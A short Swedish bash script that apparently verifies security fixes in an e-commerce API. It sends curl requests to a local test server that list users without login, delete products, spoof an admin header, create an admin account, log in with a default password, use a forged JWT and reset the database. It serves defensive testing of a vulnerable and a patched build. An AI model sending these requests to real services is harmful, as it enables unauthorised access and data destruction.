#!/usr/bin/env bash
# Säkerhetstest av e-handelsappens API. Körs endast mot en lokal testserver.
# Användning: ./testa_attacker.sh <port>   (t.ex. 5055 = original, 5056 = åtgärdad)
B="http://localhost:${1:?Ange port, t.ex. 5055}"
J='Content-Type: application/json'

steg() { echo; echo "== $1"; }

steg "1. Lista alla användare utan inloggning"
curl -s "$B/users"; echo

steg "2. Ta bort produkt 1 utan inloggning"
curl -s -X DELETE "$B/products/1"; echo

steg "3. Låtsas vara admin med egen header (X-User-Info)"
curl -s -H 'X-User-Info: {"id":1,"role":"admin"}' -X DELETE "$B/products/2"; echo

steg "4. Skapa ett eget admin-konto utan inloggning"
curl -s -X POST "$B/users" -H "$J" \
  -d '{"email":"angripare@example.com","f_name":"Ang","l_name":"Ripare","role":"admin"}'; echo

steg "5. Logga in med känt standardlösenord (Admin123)"
curl -s -X POST "$B/auth/login" -H "$J" \
  -d '{"email":"admin@example.com","password":"Admin123"}'; echo

steg "6. Förfalskad token signerad med gissad nyckel"
FALSK="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOjEsInJvbGUiOiJhZG1pbiJ9.ffI8ZQzgvP0vz9xMlUZ2HZR0-33lE5Ww1nYMDEf6XPI"
curl -s -H "Authorization: Bearer $FALSK" -X DELETE "$B/products/3"; echo

steg "7. Återställ hela databasen utan inloggning"
curl -s -w " [HTTP %{http_code}]" -X POST "$B/auth/resetDatabase"; echo
